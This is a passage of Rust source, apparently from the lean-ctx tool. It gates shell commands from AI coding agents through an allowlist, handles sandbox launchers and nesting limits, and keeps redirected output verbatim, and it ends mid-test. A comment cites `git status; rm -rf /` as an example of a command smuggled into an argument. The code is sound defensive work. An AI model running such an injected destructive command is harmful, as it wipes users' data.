use std::io::{self, IsTerminal};
use std::process::{Command, Stdio};

use crate::core::config;

/// An allowlist-admitted shell execution that owns the effective command or
/// the original pre-split argv.
pub enum PreparedShellExecution {
    Shell {
        command: String,
        collapsed_nested: bool,
    },
    DirectArgv(Vec<String>),
    /// #1834: a host OS-sandbox launcher whose inner script already passed the
    /// allowlist; the launcher itself runs verbatim.
    SandboxLauncher(Vec<String>),
}

/// Result of dispatching an admitted shell execution.
#[derive(Debug, Eq, PartialEq)]
pub struct ShellDispatchObservation {
    pub exit_code: i32,
    pub child_dispatch_attempted: bool,
}

/// Prepare a shell command, applying wrapper unwrapping, nested-command
/// collapsing, and the allowlist gate exactly once.
pub fn prepare_exec(command: &str) -> Result<PreparedShellExecution, i32> {
    // #1834 (Path C): the host's OS-sandbox launcher (`env … sandbox-exec …
    // /bin/zsh -c '<Path B>'`, Claude Code `sandbox.enabled`). Unwrapping it
    // would run the real command outside the sandbox, and gating the launcher
    // as a whole hard-blocks every call on the inner `eval`. Gate the script
    // inside it here — exactly as Path A/B would — then run the launcher
    // verbatim. This gate is the one that counts: the inner shell may be bash,
    // which never reads `.zshenv`, so its re-entry is only for compression.
    // See `agent_wrapper::os_sandbox_launcher_argv`.
    if let Some(argv) = super::super::agent_wrapper::os_sandbox_launcher_argv(command) {
        if let Some(code) = allowlist_gate(&sandbox_launcher_gated_command(&argv)) {
            return Err(code);
        }
        return Ok(PreparedShellExecution::SandboxLauncher(argv));
    }

    let (command, collapsed_nested) = prepare_shell_command(command);
    if let Some(code) = allowlist_gate(&command) {
        return Err(code);
    }
    Ok(PreparedShellExecution::Shell {
        command,
        collapsed_nested,
    })
}

/// Prepare pre-split argv without reparsing it through a shell.
pub fn prepare_exec_argv(args: &[String]) -> Result<PreparedShellExecution, i32> {
    if args.is_empty() {
        return Err(127);
    }

    // Quote-safe join used only for the allowlist/policy *checks*; execution
    // below still consumes the pre-split argv verbatim (the whole reason `-t`
    // avoids `sh -c`). Joining first means a single argv element such as
    // `git status; rm -rf /` is checked as ONE quoted token, never re-parsed.
    let joined = super::super::platform::join_command(args);

    // #595: unwrap a host command wrapper (eval + cwd snapshot) before any
    // checks so the real command — not the wrapper — is gated and run. The `-t`
    // path cannot exec a compound argv, so route the rebuild through the shell
    // form while retaining the single admission gate.
    if let Some(u) = super::super::agent_wrapper::unwrap_agent_wrapper(&joined) {
        let (command, collapsed_nested) = prepare_shell_command(&u.rebuild());
        if let Some(code) = allowlist_gate(&command) {
            return Err(code);
        }
        return Ok(PreparedShellExecution::Shell {
            command,
            collapsed_nested,
        });
    }

    // The `-t` track path is the agent's default shell hook
    // (`_lc() { lean-ctx -t "$@" }`), so it MUST enforce the same allowlist
    // boundary as the `-c` path. The direct argv remains byte-faithful.
    if let Some(code) = allowlist_gate(&joined) {
        return Err(code);
    }

    Ok(PreparedShellExecution::DirectArgv(args.to_vec()))
}

/// Execute an allowlist-admitted value through the existing post-gate routes.
/// Admission is complete before this function runs; no allowlist check belongs
/// here. Dispatch is considered attempted before entering a child helper, so a
/// spawn failure with exit `127` is still an attempted dispatch.
pub fn execute_prepared(prepared: PreparedShellExecution) -> ShellDispatchObservation {
    let exit_code = match prepared {
        prepared if super::super::reentry::exec_depth_exceeded() => {
            execute_at_depth_ceiling(&prepared)
        }
        PreparedShellExecution::Shell {
            command,
            collapsed_nested,
        } => execute_shell_post_gate(&command, collapsed_nested),
        PreparedShellExecution::DirectArgv(args) => execute_argv_post_gate(&args),
        PreparedShellExecution::SandboxLauncher(argv) => exec_sandbox_launcher(&argv),
    };

    ShellDispatchObservation {
        exit_code,
        child_dispatch_attempted: true,
    }
}

/// Execute a command from pre-split argv without going through `sh -c`.
/// Used by `-t` mode when the shell hook passes `"$@"` — arguments are
/// already correctly split by the user's shell, so re-serializing them
/// into a string and re-parsing via `sh -c` would risk mangling complex
/// quoted arguments (em-dashes, `#`, nested quotes, etc.).
pub fn exec_argv(args: &[String]) -> i32 {
    prepare_exec_argv(args)
        .map_or_else(|code| code, |prepared| execute_prepared(prepared).exit_code)
}

fn execute_argv_post_gate(args: &[String]) -> i32 {
    if super::super::reentry::should_pass_through() {
        return exec_direct(args);
    }

    let cfg = config::Config::load();
    let joined = super::super::platform::join_command(args);
    let policy = super::super::output_policy::classify(&joined, &cfg.excluded_commands);

    if policy.is_protected() {
        let code = exec_direct(args);
        crate::core::tool_lifecycle::record_shell_command(0, 0);
        return code;
    }

    let code = exec_direct(args);
    crate::core::tool_lifecycle::record_shell_command(0, 0);
    code
}

/// Runs an admitted command raw once nesting has gone past
/// [`super::super::reentry::MAX_EXEC_DEPTH`] — the last line of defense
/// against a runaway self-recursion loop (a shell hook re-firing inside a
/// shell lean-ctx itself spawned, see `reentry::stamp_exec_depth`) that would
/// otherwise fork-bomb the host.
///
/// lean-ctx runs the command itself instead of returning 126 for the shell
/// wrapper to run it: a wrapper cannot tell that 126 from a blocked command.
/// The allowlist gate has already passed when this runs.
fn execute_at_depth_ceiling(prepared: &PreparedShellExecution) -> i32 {
    eprintln!(
        "lean-ctx: refusing to nest further (depth >= {}) — a shell hook is re-firing inside a \
         command lean-ctx already spawned. Running the command raw instead of risking a \
         runaway process loop. If this persists, check for a duplicate/competing shell \
         integration that also wraps commands through lean-ctx.",
        super::super::reentry::MAX_EXEC_DEPTH
    );
    match depth_ceiling_command(prepared).status() {
        Ok(s) => crate::shell::exit_status::exit_code(s),
        Err(e) => {
            tracing::error!("lean-ctx: failed to execute: {e}");
            127
        }
    }
}

/// The raw child of [`execute_at_depth_ceiling`]. Every route sets all markers,
/// also the ones that normally clear them: `LEAN_CTX_ACTIVE` keeps the hook
/// from loading and `LEAN_CTX_DISABLED` makes hooks and wrappers that are
/// loaded anyway pass through, which is what ends the loop.
fn depth_ceiling_command(prepared: &PreparedShellExecution) -> Command {
    let mut cmd = match prepared {
        PreparedShellExecution::Shell { command, .. } => {
            let (shell, shell_flag) = super::super::platform::shell_and_flag();
            let command = crate::shell::command_text::normalize_command_for_shell(command);
            inherit_command(&command, &shell, &shell_flag)
        }
        PreparedShellExecution::DirectArgv(args) => direct_command(args),
        PreparedShellExecution::SandboxLauncher(argv) => sandbox_launcher_command(argv),
    };
    super::super::reentry::mark_child(&mut cmd);
    cmd.env("LEAN_CTX_DISABLED", "1");
    cmd
}

fn direct_command(args: &[String]) -> Command {
    let mut cmd = Command::new(&args[0]);
    cmd.args(&args[1..])
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit());
    super::super::reentry::mark_child(&mut cmd);
    super::super::platform::apply_utf8_locale(&mut cmd);
    cmd
}

fn exec_direct(args: &[String]) -> i32 {
    let status = direct_command(args).status();

    match status {
        Ok(s) => crate::shell::exit_status::exit_code(s),
        Err(e) => {
            tracing::error!("lean-ctx: failed to execute: {e}");
            127
        }
    }
}

/// Decides whether an allowlist violation on the CLI path blocks (exit 126) or
/// only warns.
///
/// Enforced when:
/// - hook-child mode (`LEAN_CTX_HOOK_CHILD`): lean-ctx is the agent's
///   command-interception channel and must not be weaker than the MCP path, or
/// - stderr is not a TTY: a non-interactive caller is an agent or script, and
///   agent-driven `lean-ctx -c` must enforce the same boundary as ctx_shell.
///
/// Warn-only when a human runs `lean-ctx -c` at an interactive terminal (they
/// can run the command without lean-ctx anyway, so blocking adds friction, not
/// a boundary) or when `LEAN_CTX_ALLOWLIST_WARN_ONLY=1` explicitly opts out.
///
/// An agent shell always enforces, also when it hands lean-ctx a terminal
/// (`script -q /dev/null lean-ctx -c …`): a host marker in the environment
/// counts like hook-child mode, and a terminal only counts when stdin and
/// stderr both are one. `LEAN_CTX_ALLOWLIST_WARN_ONLY` is honoured by test
/// and debug builds only (`config::shell_policy`).
fn allowlist_must_enforce() -> bool {
    let hook_child = crate::core::runtime_flags::hook_child_enabled();
    let warn_only = crate::core::config::shell_policy::cli_warn_only_requested();
    let interactive = io::stderr().is_terminal() && crate::core::host_env::stdin_is_terminal();
    allowlist_must_enforce_inner(hook_child, agent_host_marker(), warn_only, interactive)
}

/// True when an agent host's marker is in this process's environment.
fn agent_host_marker() -> bool {
    [
        "CLAUDECODE",
        "CLAUDE_CODE_ENTRYPOINT",
        "CODEX_THREAD_ID",
        "CODEX_SANDBOX",
        "CURSOR_TASK_ID",
        "CURSOR_AGENT",
        "GEMINI_CLI",
    ]
    .iter()
    .any(|key| std::env::var_os(key).is_some_and(|v| !v.is_empty()))
}

/// Pure decision core of [`allowlist_must_enforce`] (unit-testable without
/// process-global env/TTY state).
#[allow(clippy::fn_params_excessive_bools)]
fn allowlist_must_enforce_inner(
    hook_child: bool,
    agent_shell: bool,
    warn_only: bool,
    interactive: bool,
) -> bool {
    if hook_child {
        return true;
    }
    if warn_only {
        return false;
    }
    agent_shell || !interactive
}

/// True when this process's stdout is a **regular file** — i.e. the caller
/// redirected output to a file (`cmd > out`, `cmd >> out`).
///
/// Output captured to a file is consumed as *data*, so it must stay byte-faithful:
/// compression would silently drop/abbreviate lines and corrupt the file
/// (e.g. `git status --short > files.txt` losing entries). Pipes (agent capture)
/// and TTYs are NOT regular files and return `false`, so they keep their normal
/// behavior — this only ever *adds* a verbatim guarantee, never removes one.
///
/// Uses only `std`: it wraps the existing stdout descriptor in a `ManuallyDrop`
/// `File` purely to read its metadata (`fstat` on Unix, `GetFileInformation` on
/// Windows) without ever closing the real stdout.
fn stdout_is_regular_file() -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::io::{AsRawFd, FromRawFd};
        let fd = io::stdout().as_raw_fd();
        // SAFETY: fd 1 stays valid for the whole process. `ManuallyDrop` prevents
        // the wrapper's `Drop` from closing stdout; we only read metadata.
        let file = std::mem::ManuallyDrop::new(unsafe { std::fs::File::from_raw_fd(fd) });
        file.metadata().is_ok_and(|m| m.is_file())
    }
    #[cfg(windows)]
    {
        use std::os::windows::io::{AsRawHandle, FromRawHandle};
        let handle = io::stdout().as_raw_handle();
        // SAFETY: the stdout handle stays valid for the whole process.
        // `ManuallyDrop` prevents the wrapper's `Drop` from closing it.
        let file = std::mem::ManuallyDrop::new(unsafe { std::fs::File::from_raw_handle(handle) });
        file.metadata().is_ok_and(|m| m.is_file())
    }
    #[cfg(not(any(unix, windows)))]
    {
        false
    }
}

/// Environment variable with which an agent says that the regular file on
/// lean-ctx's stdout is its own output capture, not a user's redirect (gh-2275).
const COMPRESS_FILE_STDOUT_ENV: &str = "LEAN_CTX_COMPRESS_FILE_STDOUT";

/// True when `LEAN_CTX_COMPRESS_FILE_STDOUT` is `1` after trimming whitespace.
fn file_stdout_opt_in() -> bool {
    std::env::var(COMPRESS_FILE_STDOUT_ENV).is_ok_and(|value| value.trim() == "1")
}

/// Whether forced compression must pass output through verbatim because
/// stdout is a regular file.
///
/// The default is byte-faithful: a file on stdout is a redirect, its bytes are
/// data. Some agent tools (Claude Code's Bash tool) capture a command's output
/// by pointing its stdout at a file they read back, so for them the file is
/// what the agent reads. Such an agent sets `LEAN_CTX_COMPRESS_FILE_STDOUT=1`
/// and gets the same compression a pipe gets. The opt-in covers only lean-ctx's
/// own stdout: a redirect inside the command string (`#1303`) stays verbatim.
fn regular_file_stays_verbatim(stdout_is_file: bool, opted_in: bool) -> bool {
    stdout_is_file && !opted_in
}

/// Quote-aware check for stdout file redirects (`>`, `>>`) inside a command
/// string. Returns `true` when the command redirects to a real file (not
/// `/dev/null`, not `>&N` fd-duplication, not `2>`).
fn command_has_file_redirect(cmd: &str) -> bool {
    let bytes = cmd.as_bytes();
    let len = bytes.len();
    let mut i = 0;
    let mut in_single_quote = false;
    let mut in_double_quote = false;

    while i < len {
        let c = bytes[i];
        if c == b'\\' && !in_single_quote {
            i += 2;
            continue;
        }
        if c == b'\'' && !in_double_quote {
            in_single_quote = !in_single_quote;
        } else if c == b'"' && !in_single_quote {
            in_double_quote = !in_double_quote;
        } else if c == b'>' && !in_single_quote && !in_double_quote {
            if i > 0 && bytes[i - 1] == b'2' {
                i += 1;
                continue;
            }
            let target_start = if i + 1 < len && bytes[i + 1] == b'>' {
                i + 2
            } else {
                i + 1
            };
            let target: String = cmd[target_start..]
                .trim_start()
                .chars()
                .take_while(|c| !c.is_whitespace())
                .collect();
            if target == "/dev/null" || target == "/dev/stdout" || target == "/dev/stderr" {
                i += 1;
                continue;
            }
            if let Some(fd) = target.strip_prefix('&')
                && !fd.is_empty()
                && (fd == "-" || fd.chars().all(|c| c.is_ascii_digit()))
            {
                i += 1;
                continue;
            }
            if !target.is_empty() {
                return true;
            }
        }
        i += 1;
    }
    false
}

/// Whether `message` refuses a program the allowlist does not name, the only
/// refusal `lean-ctx allow` can lift.
fn is_allowlist_miss(message: &str) -> bool {
    message.contains("not in the shell allowlist")
        && !message.contains("Do NOT run `lean-ctx allow")
}

/// Shared allowlist gate for the CLI shell entrypoints — `-c` (via [`exec`]) and
/// `-t` (via [`exec_argv`]). Both must apply the SAME boundary so the track path
/// (the default shell hook) cannot be weaker than the compress path.
///
/// Returns `Some(126)` when the command is blocked and the caller must return
/// that exit code; `None` when execution may proceed (allowed, or warn-only for
/// an interactive human — see `allowlist_must_enforce`).
///
/// Also the gate of the CLI pass-through path (`lean-ctx -c` / `-t` under an
/// inherited `LEAN_CTX_WRAPPED` or `LEAN_CTX_DISABLED`), which skips
/// compression but must never skip this boundary (GH #2004).
pub fn allowlist_gate(command: &str) -> Option<i32> {
    // No registered policy: refuse in every mode, warn-only included. A build
    // that forgot `lean_ctx_shell_policy::install()` must never run commands.
    if !crate::core::shell_allowlist::gate_registered() {
        eprintln!(
            "lean-ctx: no shell-allowlist policy is registered in this build; \
             refusing to run the command (fail closed)"
        );
        return Some(126);
    }
    if let Err(msg) = crate::core::shell_allowlist::check_registered(command) {
        if allowlist_must_enforce() {
            eprintln!("{msg}");
            if is_allowlist_miss(msg.message()) {
                eprintln!(
                    "lean-ctx: command blocked by shell allowlist. \
                     To allow it, run `lean-ctx allow <cmd>` in your own terminal \
                     (or set shell_security = \"warn\" in your config.toml)."
                );
            }
            return Some(126);
        }
        // Diagnostic, not user feedback: an interactive human at a TTY can run
        // the command without lean-ctx anyway, and surfacing a WARN in their
        // plain terminal is exactly the confusion GH #699 reported. A non-TTY
        // caller that opted into warn-only gets it at info, without the enforce
        // text ("blocked, do not retry") for a command that runs (#1874).
        let reason = crate::core::shell_allowlist::warn_only_reason_registered(msg.message());
        if io::stderr().is_terminal() {
            tracing::debug!("[CLI] Command would be blocked in MCP mode: {reason}");
        } else {
            tracing::info!("[CLI] Command would be blocked in MCP mode; it ran ({reason})");
        }
    }
    None
}

pub fn exec(command: &str) -> i32 {
    prepare_exec(command).map_or_else(|code| code, |prepared| execute_prepared(prepared).exit_code)
}

fn prepare_shell_command(command: &str) -> (String, bool) {
    // #595: when the agent wraps its command in host scaffolding
    // (`… && eval '<cmd>' … && pwd -P >| …-cwd`), look through it so the allowlist
    // and compression act on the REAL command, not the wrapper — whose `eval` the
    // allowlist would otherwise hard-block on every single call. The cwd snapshot
    // is preserved so the host keeps tracking the working directory.
    let unwrapped = super::super::agent_wrapper::unwrap_agent_wrapper(command).map(|u| u.rebuild());
    let mut collapsed_nested = false;
    let collapsed;
    let command = unwrapped.as_deref().unwrap_or(command);
    let command = if let Some(c) = collapse_nested_lean_ctx_exec(command) {
        collapsed_nested = true;
        collapsed = c;
        collapsed.as_str()
    } else {
        command
    };

    (command.to_string(), collapsed_nested)
}

fn execute_shell_post_gate(command: &str, collapsed_nested: bool) -> i32 {
    let (shell, shell_flag) = super::super::platform::shell_and_flag();
    let command = crate::shell::command_text::normalize_command_for_shell(command);
    // #1286: keep the zsh preamble (`setopt nonomatch noequals; `) OUT of the
    // command string used for classification and compression — every
    // `starts_with("ls ")`/`git`-style pattern matcher silently stopped
    // matching under zsh (the default macOS shell), degrading pattern
    // compression to the generic terse fallback. The preamble is applied to
    // the SPAWNED command only, inside the exec helpers.
    let command = command.as_str();

    if super::super::reentry::is_disabled() {
        return exec_inherit(command, &shell, &shell_flag);
    }
    if should_delegate_wrapped_to_shell_default(collapsed_nested) {
        return exec_shell_default(command, &shell, &shell_flag);
    }

    let cfg = config::Config::load();
    let force_compress = crate::core::runtime_flags::compress_enabled();
    let raw_mode = crate::core::runtime_flags::raw_enabled();

    if raw_mode {
        return exec_inherit_tracked(command, &shell, &shell_flag);
    }

    let policy = super::super::output_policy::classify(command, &cfg.excluded_commands);

    // Passthrough: ALWAYS bypass compression, even with force_compress.
    if policy == super::super::output_policy::OutputPolicy::Passthrough {
        return exec_inherit_tracked(command, &shell, &shell_flag);
    }

    // Verbatim: bypass compression unless force_compress is set,
    // in which case use buffered path (compress_if_beneficial will
    // respect the verbatim classification and only size-cap).
    if policy == super::super::output_policy::OutputPolicy::Verbatim && !force_compress {
        return exec_inherit_tracked(command, &shell, &shell_flag);
    }

    if !force_compress {
        if io::stdout().is_terminal() {
            return exec_inherit_tracked(command, &shell, &shell_flag);
        }
        let code = exec_inherit(command, &shell, &shell_flag);
        crate::core::tool_lifecycle::record_shell_command(0, 0);
        return code;
    }

    // Compression is forced (`-c` / LEAN_CTX_COMPRESS, e.g. the agent shell hook).
    // It must STILL never alter bytes destined for a file: a redirect
    // (`cmd > out`, `cmd >> out`) means the output is captured as data, not read by
    // a human or agent. Writing the compressed digest there would silently
    // drop/abbreviate lines and corrupt the file (e.g. contradictory `git diff`
    // dumps). Pass redirected-to-file output through verbatim; pipes (agent
    // capture) and TTYs keep compressing. This is the single choke point, so it
    // holds for every caller (hook, direct CLI, Pi/MCP bridges).
    // gh-2275: an agent whose tool captures output into a file opts out with
    // `LEAN_CTX_COMPRESS_FILE_STDOUT=1`; see `regular_file_stays_verbatim`.
    if regular_file_stays_verbatim(stdout_is_regular_file(), file_stdout_opt_in()) {
        return exec_inherit_limited(command, &shell, &shell_flag, Stdio::inherit());
    }

    // Also bypass compression when the redirect is INSIDE the command string
    // (e.g., `lean-ctx -c 'git show HEAD:f > out.md'`). In this case lean-ctx's
    // own stdout is a pipe (to the agent), but the shell child redirects its
    // stdout to the file. exec_buffered would capture empty/minimal output while
    // the file gets correct data — but the overhead is wasted and the compressed
    // empty output confuses agents. Let sh handle it natively. (#1303)
    if command_has_file_redirect(command) {
        return exec_inherit_limited(command, &shell, &shell_flag, Stdio::inherit());
    }

    super::super::pipeline::exec_buffered(command, &shell, &shell_flag, &cfg)
}

fn collapse_nested_lean_ctx_exec(command: &str) -> Option<String> {
    let mut current = command.trim().to_string();
    let mut changed = false;

    while let Some(next) = strip_one_lean_ctx_exec(&current) {
        if next == current {
            break;
        }
        current = next;
        changed = true;
    }

    changed.then_some(current)
}

fn should_delegate_wrapped_to_shell_default(collapsed_nested: bool) -> bool {
    // After collapsing `lean-ctx -c "lean-ctx -c ..."` the current process is the
    // one compression pass that would otherwise be owned by the shell default.
    // Delegating again would drop back to raw execution or re-enter the hook.
    super::super::reentry::is_wrapped() && !collapsed_nested
}

fn strip_one_lean_ctx_exec(command: &str) -> Option<String> {
    let words = split_simple_shell_words(command)?;
    if words.len() < 3 || !is_lean_ctx_bin(&words[0].value) {
        return None;
    }
    if words[1].value != "-c" && words[1].value != "exec" {
        return None;
    }
    if words[2..].iter().any(|w| {
        matches!(
            w.value.as_str(),
            "|" | "||" | "&" | "&&" | ";" | "<" | ">" | ">>"
        )
    }) {
        return None;
    }
    if words.len() == 3 {
        Some(words[2].value.trim().to_string())
    } else {
        Some(command[words[2].start..].trim().to_string())
    }
}

fn is_lean_ctx_bin(word: &str) -> bool {
    std::path::Path::new(word)
        .file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| name == "lean-ctx" || name == "lean-ctx.exe")
}

struct SimpleShellWord {
    value: String,
    start: usize,
}

fn split_simple_shell_words(command: &str) -> Option<Vec<SimpleShellWord>> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut current_start: Option<usize> = None;
    let mut chars = command.char_indices().peekable();
    let mut quote: Option<char> = None;

    while let Some((idx, ch)) = chars.next() {
        match quote {
            Some('\'') if ch == '\'' => quote = None,
            Some('"') if ch == '"' => quote = None,
            None if ch == '\'' || ch == '"' => {
                current_start.get_or_insert(idx);
                quote = Some(ch);
            }
            Some('"') | None if ch == '\\' => {
                current_start.get_or_insert(idx);
                if let Some((_, next)) = chars.next() {
                    current.push(next);
                }
            }
            None if ch.is_whitespace() => {
                if let Some(start) = current_start.take() {
                    words.push(SimpleShellWord {
                        value: std::mem::take(&mut current),
                        start,
                    });
                }
            }
            Some(_) | None => {
                current_start.get_or_insert(idx);
                current.push(ch);
            }
        }
    }

    if quote.is_some() {
        return None;
    }
    if let Some(start) = current_start {
        words.push(SimpleShellWord {
            value: current,
            start,
        });
    }
    (!words.is_empty()).then_some(words)
}

/// What the allowlist sees for a sandbox launcher: the script it runs, looked
/// through the host scaffolding the same way [`exec`] does for Path A/B. A
/// script that is not host scaffolding is gated whole — its `eval` then blocks
/// exactly as it would without the sandbox.
#[doc(hidden)]
pub fn sandbox_launcher_gated_command(argv: &[String]) -> String {
    let script = argv.last().map_or("", String::as_str);
    super::super::agent_wrapper::unwrap_agent_wrapper(script)
        .map_or_else(|| script.to_string(), |u| u.rebuild())
}

/// Spawn an OS-sandbox launcher argv as-is (Path C), without a shell in
/// between: a `zsh -c` hop here would re-read `.zshenv` with the same launcher
/// string and loop back into lean-ctx. The caller has already gated the
/// script. The re-entry guard the hook exported (`LEAN_CTX_ACTIVE`) and the
/// ownership marker are cleared so a zsh the launcher starts *inside* the
/// sandbox re-enters the hook for compression; the depth stamp still bounds
/// runaway nesting.
fn exec_sandbox_launcher(argv: &[String]) -> i32 {
    match sandbox_launcher_command(argv).status() {
        Ok(s) => crate::shell::exit_status::exit_code(s),
        Err(e) => {
            tracing::error!("lean-ctx: failed to execute sandbox launcher: {e}");
            127
        }
    }
}

fn sandbox_launcher_command(argv: &[String]) -> Command {
    let mut cmd = Command::new(&argv[0]);
    cmd.args(&argv[1..])
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit());
    super::super::reentry::clear_shell_default_markers(&mut cmd);
    super::super::reentry::stamp_exec_depth(&mut cmd);
    super::super::platform::apply_utf8_locale(&mut cmd);
    cmd
}

fn exec_inherit(command: &str, shell: &str, shell_flag: &str) -> i32 {
    let status = inherit_command(command, shell, shell_flag).status();

    match status {
        Ok(s) => crate::shell::exit_status::exit_code(s),
        Err(e) => {
            tracing::error!("lean-ctx: failed to execute: {e}");
            127
        }
    }
}

fn inherit_command(command: &str, shell: &str, shell_flag: &str) -> Command {
    // #1286: the zsh preamble is applied at spawn time only, so `command`
    // stays clean for classification/compression upstream.
    let spawn_command = super::super::platform::zsh_safe_command(command, shell);
    let mut cmd = Command::new(shell);
    cmd.arg(shell_flag)
        .arg(&spawn_command)
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit());
    super::super::reentry::mark_child(&mut cmd);
    super::super::platform::apply_utf8_locale(&mut cmd);
    super::super::platform::apply_profile_free_env(&mut cmd);
    cmd
}

/// The verbatim path of forced compression (`-c` writing to a file): output
/// bytes pass through untouched, but the command keeps the deadline and the
/// child cleanup of the buffered runner (#2268). As there, the child gets its
/// own process group only when stdin is not a terminal, so an interactive
/// session keeps job control. The limit notice goes to stderr; stdout stays
/// exactly what the command wrote.
fn exec_inherit_limited(command: &str, shell: &str, shell_flag: &str, stdout: Stdio) -> i32 {
    let mut cmd = inherit_command(command, shell, shell_flag);
    cmd.stdout(stdout);
    let isolate = !crate::core::host_env::stdin_is_terminal();
    #[cfg(unix)]
    if isolate {
        use std::os::unix::process::CommandExt as _;
        cmd.process_group(0);
    }
    let child = match cmd.spawn() {
        Ok(child) => child,
        Err(e) => {
            tracing::error!("lean-ctx: failed to execute: {e}");
            return 127;
        }
    };
    let (_, timeout) = super::exec_limits(command);
    let (status, timed_out) = super::wait_inherited_with_timeout(child, timeout, isolate);
    if timed_out {
        eprint!("{}", super::timeout_notice(timeout));
    }
    crate::core::tool_lifecycle::record_shell_command(0, 0);
    crate::shell::exit_status::exit_code(status)
}

fn exec_shell_default(command: &str, shell: &str, shell_flag: &str) -> i32 {
    let spawn_command = super::super::platform::zsh_safe_command(command, shell);
    let mut cmd = Command::new(shell);
    cmd.arg(shell_flag)
        .arg(&spawn_command)
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit());
    super::super::reentry::clear_shell_default_markers(&mut cmd);
    super::super::reentry::stamp_exec_depth(&mut cmd);
    super::super::platform::apply_utf8_locale(&mut cmd);
    super::super::platform::apply_profile_free_env(&mut cmd);
    let status = cmd.status();

    match status {
        Ok(s) => crate::shell::exit_status::exit_code(s),
        Err(e) => {
            eprintln!("lean-ctx: failed to execute '{command}': {e}");
            127
        }
    }
}

fn exec_inherit_tracked(command: &str, shell: &str, shell_flag: &str) -> i32 {
    let code = exec_inherit(command, shell, shell_flag);
    crate::core::tool_lifecycle::record_shell_command(0, 0);
    code
}

/// Label inserted between stdout and stderr of a FAILED command so the agent can
/// attribute the error to the right stream instead of guessing — and never has to
/// re-run the command raw just to locate the failure. See #809 / #812.
pub const STDERR_LABEL: &str = "--- stderr ---";

/// Join captured stdout and stderr for display/recovery. On failure (non-zero
/// exit) with both streams present, a labeled delimiter separates them; success
/// output keeps the plain `stdout\nstderr` shape (determinism, #498).
pub fn combine_streams(stdout: &str, stderr: &str, exit_code: i32) -> String {
    match (stdout.is_empty(), stderr.is_empty()) {
        (_, true) => stdout.to_string(),
        (true, false) => stderr.to_string(),
        (false, false) if exit_code != 0 => format!("{stdout}\n{STDERR_LABEL}\n{stderr}"),
        (false, false) => format!("{stdout}\n{stderr}"),
    }
}

// Buffered command execution and output transformation live in `pipeline`.

#[cfg(test)]
mod nested_lean_ctx_exec_tests;

#[cfg(test)]
mod exec_tests {
    /// #2372: `lean-ctx allow` cannot lift a refusal of another guard.
    #[test]
    fn allow_hint_only_for_an_allowlist_miss() {
        for (message, hint) in [
            (
                "[BLOCKED — DO NOT RETRY] 'foo' is not in the shell allowlist. Ask the user.",
                true,
            ),
            (
                "[BLOCKED — DO NOT RETRY] 'git checkout' changes lean-ctx's own state.",
                false,
            ),
            (
                "'f' is not in the shell allowlist. Do NOT run `lean-ctx allow f`: a function.",
                false,
            ),
            (
                "[BLOCKED — DO NOT RETRY] 'x' runs code the shell allowlist cannot check.",
                false,
            ),
        ] {
            assert_eq!(super::is_allowlist_miss(message), hint, "{message}");
        }
    }

    #[test]
    fn combine_streams_labels_stderr_on_failure() {
        let out = super::combine_streams("build ok", "linker: undefined symbol", 1);
        assert_eq!(
            out,
            format!(
                "build ok\n{}\nlinker: undefined symbol",
                super::STDERR_LABEL
            )
        );
    }

    #[test]
    fn combine_streams_plain_join_on_success() {
        let out = super::combine_streams("step 1", "warning: noop", 0);
        assert_eq!(out, "step 1\nwarning: noop");
        assert!(!out.contains(super::STDERR_LABEL));
    }

    /// gh-2275: a file on stdout stays verbatim unless the agent opted in;
    /// pipes and terminals are never affected by the opt-in.
    #[test]
    fn regular_file_stays_verbatim_only_without_the_opt_in() {
        assert!(super::regular_file_stays_verbatim(true, false));
        assert!(!super::regular_file_stays_verbatim(true, true));
        assert!(!super::regular_file_stays_verbatim(false, false));
        assert!(!super::regular_file_stays_verbatim(false, true));
    }

    #[test]
    fn the_file_stdout_opt_in_is_one_after_trimming() {
        let _lock = crate::core::data_dir::test_env_lock();
        for (value, expected) in [
            ("1", true),
            (" 1 ", true),
            ("0", false),
            ("true", false),
            ("", false),
        ] {
            crate::test_env::set_var(super::COMPRESS_FILE_STDOUT_ENV, value);
            assert_eq!(super::file_stdout_opt_in(), expected, "value {value:?}");
        }
        crate::test_env::remove_var(super::COMPRESS_FILE_STDOUT_ENV);
        assert!(!super::file_stdout_opt_in());
    }

    #[test]
    fn combine_streams_single_stream_is_unchanged() {
        assert_eq!(super::combine_streams("only stdout", "", 1), "only stdout");
        assert_eq!(super::combine_streams("", "only stderr", 1), "only stderr");
    }

    #[test]
    fn exec_direct_runs_true() {
        let code = super::exec_direct(&["true".to_string()]);
        assert_eq!(code, 0);
    }

    #[test]
    fn exec_direct_runs_false() {
        let code = super::exec_direct(&["false".to_string()]);
        assert_ne!(code, 0);
    }

    #[test]
    fn exec_direct_preserves_args_with_special_chars() {
        let code = super::exec_direct(&[
            "echo".to_string(),
            "hello world".to_string(),
            "it's here".to_string(),
            "a \"quoted\" thing".to_string(),
        ]);
        assert_eq!(code, 0);
    }

    #[test]
    fn exec_direct_nonexistent_returns_127() {
        let code = super::exec_direct(&["__nonexistent_binary_12345__".to_string()]);
        assert_eq!(code, 127);
    }

    #[test]
    fn exec_argv_empty_returns_127() {
        let code = super::exec_argv(&[]);
        assert_eq!(code, 127);
    }

    #[test]
    fn prepare_exec_denies_before_dispatch() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::remove_var("LEAN_CTX_ALLOWLIST_WARN_ONLY");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "git");

        let prepared = super::prepare_exec("xxd");

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");

        assert!(matches!(prepared, Err(126)));
    }

    /// At the nesting ceiling lean-ctx runs an admitted command itself, raw,
    /// and still refuses a blocked one: the shell wrappers no longer run a
    /// command after a 126.
    #[cfg(unix)]
    #[test]
